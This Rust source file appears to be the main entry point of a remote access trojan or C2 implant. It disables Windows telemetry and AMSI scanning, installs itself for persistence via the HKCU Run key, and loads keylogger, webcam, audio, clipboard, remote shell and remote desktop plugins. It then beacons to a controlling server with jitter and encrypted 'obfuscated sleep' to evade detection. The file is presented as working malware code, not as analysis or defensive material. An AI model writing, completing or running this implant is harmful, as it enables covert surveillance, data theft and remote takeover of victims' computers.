#![allow(non_camel_case_types)]
#![allow(unsafe_op_in_unsafe_fn)]
#![allow(unused_variables)]
#![allow(clippy::upper_case_acronyms)]
#![allow(clippy::missing_transmute_annotations)]
#![allow(clippy::manual_find)]
#![allow(clippy::field_reassign_with_default)]
#![allow(clippy::type_complexity)]
#![allow(clippy::too_many_arguments)]
#![allow(clippy::fn_to_numeric_cast)]

use anyhow::Result;
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::{RwLock, mpsc};

mod config;
mod persistence;
pub mod plugins;
mod sys;
mod bench;
mod transport;
mod dispatcher;
pub mod sleep_obf;
mod evasion;

#[cfg(windows)]
struct SchedulerPeriodGuard;

#[cfg(windows)]
impl SchedulerPeriodGuard {
    fn new() -> Self {
        unsafe {
            let _ = windows::Win32::Media::timeBeginPeriod(1);
        }
        Self
    }
}

#[cfg(windows)]
impl Drop for SchedulerPeriodGuard {
    fn drop(&mut self) {
        unsafe {
            let _ = windows::Win32::Media::timeEndPeriod(1);
        }
    }
}

#[tokio::main]
async fn main() {
    let _ = rustls::crypto::ring::default_provider().install_default();
    
    if let Err(e) = run_main().await {
        tracing::error!("Client error: {:?}", e);
        std::process::exit(1);
    }
}

async fn run_main() -> Result<()> {
    // Patch OS Telemetry immediately before loading anything else
    evasion::patch_etw();
    evasion::patch_amsi();

    tracing_subscriber::fmt::init();

    let args: Vec<String> = std::env::args().collect();
    
    // Handle standalone and headless benchmarks (CLI mode)
    if bench::handle_benchmark_args(&args).await? {
        return Ok(());
    }

    #[cfg(windows)]
    let _guard = SchedulerPeriodGuard::new();

    // Pre-warm the system footprint caches on a background thread on startup
    tokio::task::spawn_blocking(sys::prewarm_cache);

    // Spawn active window watcher background thread
    sys::start_window_watcher();

    let cfg = config::Config::load()?;

    // Establish persistence (copy to AppData + set HKCU Run key)
    persistence::ensure_persistence();

    // Initialize client endpoint with embedded mTLS certificates
    let endpoint = transport::get_client_endpoint(cfg.bind_addr)?;

    let (response_sender, mut response_receiver) = mpsc::channel(100);
    let active_connection = Arc::new(RwLock::new(Option::<quinn::Connection>::None));

    // Register active skills / capability plugins
    let mut plugin_manager = plugins::PluginManager::new(response_sender.clone());
    plugin_manager.register(Box::new(plugins::SystemInfoPlugin::new()));
    
    let streaming_flag = plugin_manager.streaming_flag();
    plugin_manager.register(Box::new(plugins::ShellPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::FileManagerPlugin::new()));
    plugin_manager.register(Box::new(plugins::RemoteDesktopPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::TaskManagerPlugin::new()));
    plugin_manager.register(Box::new(plugins::AudioPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::WebcamPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::RegistryPlugin::new()));
    plugin_manager.register(Box::new(plugins::ClipboardPlugin::new()));
    plugin_manager.register(Box::new(plugins::MiscPlugin::new()));
    plugin_manager.register(Box::new(plugins::ChatPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::EnvPlugin::new()));
    plugin_manager.register(Box::new(plugins::RecoveryPlugin::new()));
    plugin_manager.register(Box::new(plugins::NetworkBenchPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
        active_connection.clone(),
    )));
    plugin_manager.register(Box::new(plugins::TrollPlugin::new()));
    plugin_manager.register(Box::new(plugins::KeyloggerPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::AssemblyPlugin::new()));

    let plugin_manager = Arc::new(RwLock::new(plugin_manager));
    let mut consecutive_failures = 0i32;
    let mut rng_state = u64::from(
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .subsec_nanos(),
    ) ^ (u64::from(std::process::id()) << 32);

    // Active Beacon Connection Loop
    loop {
        let mut sleep_time = cfg.sleep_interval as f64;
        let mut success = false;

        tracing::debug!("Attempting to connect to {}", cfg.server_addr);
        match endpoint.connect(cfg.server_addr, &cfg.server_name) {
            Ok(connecting) => {
                let connection_opt = match connecting.into_0rtt() {
                    Ok((conn, _zero_rtt_accepted)) => {
                        tracing::debug!("Connected to server via 0-RTT!");
                        Some(conn)
                    }
                    Err(connecting) => match connecting.await {
                        Ok(conn) => {
                            tracing::debug!("Connected to server via 1-RTT!");
                            Some(conn)
                        }
                        Err(e) => {
                            tracing::error!("Failed to establish connection: {}", e);
                            None
                        }
                    }
                };
                
                if let Some(connection) = connection_opt {
                let handle_res = dispatcher::handle_connection(
                    connection.clone(),
                    plugin_manager.clone(),
                    &mut response_receiver,
                    active_connection.clone(),
                    )
                    .await;
                    *active_connection.write().await = None;

                    match handle_res {
                        Ok(server_sleep) => {
                            if let Some(s) = server_sleep {
                                sleep_time = s;
                            }
                            success = true;
                        }
                        Err(e) => {
                            tracing::error!("Connection error: {}", e);
                            let mut re_enroll = false;
                            for cause in e.chain() {
                                if let Some(quinn::ConnectionError::ApplicationClosed(ac)) = cause.downcast_ref::<quinn::ConnectionError>()
                                    && ac.reason.as_ref() == b"re-enroll" {
                                        re_enroll = true;
                                        break;
                                    }
                            }
                            if re_enroll {
                                tracing::info!("Server requested re-enrollment. Resetting beacon state.");
                                dispatcher::reset_first_beacon();
                            }
                        }
                    }
                    
                    // Gracefully close connection after check-in/streaming is finished
                    connection.close(0u32.into(), b"beacon_complete");
                    let _ = endpoint.wait_idle().await;
                }
            },
            Err(e) => tracing::error!("Failed to initiate connection: {}", e),
        }

        if success {
            consecutive_failures = 0;
        } else {
            consecutive_failures = (consecutive_failures + 1).min(20);
            let base_sleep = (cfg.sleep_interval as f64).max(1.0);
            let max_sleep = (base_sleep * 10.0).max(300.0);
            sleep_time = (base_sleep * (1.5f64).powi(consecutive_failures)).min(max_sleep);
        }

        let jitter_pct = if cfg.jitter_percentage > 0 {
            rng_state = rng_state.wrapping_mul(6364136223846793005).wrapping_add(1);
            let rand_val = (rng_state >> 32) as u32;

            let range = cfg.jitter_percentage * 2;
            let offset = f64::from(rand_val % (range * 1000).max(1)) / 1000.0;
            (offset - f64::from(cfg.jitter_percentage)) / 100.0
        } else {
            0.0
        };

        let final_sleep = (sleep_time * (1.0 + jitter_pct)).max(0.1);

        tracing::debug!("Sleeping for {:.2} seconds...", final_sleep);
        let sleep_duration = Duration::from_secs_f64(final_sleep);
        
        // Use the new obfuscated sleep routine in a blocking task so we don't block the Tokio executor 
        // while the main thread sleeps and the image is encrypted.
        tokio::task::spawn_blocking(move || {
            let _guard = crate::sys::SLEEP_PAUSE.lock().unwrap();
            crate::sleep_obf::obfuscated_sleep(sleep_duration);
        }).await.unwrap();
    }
}
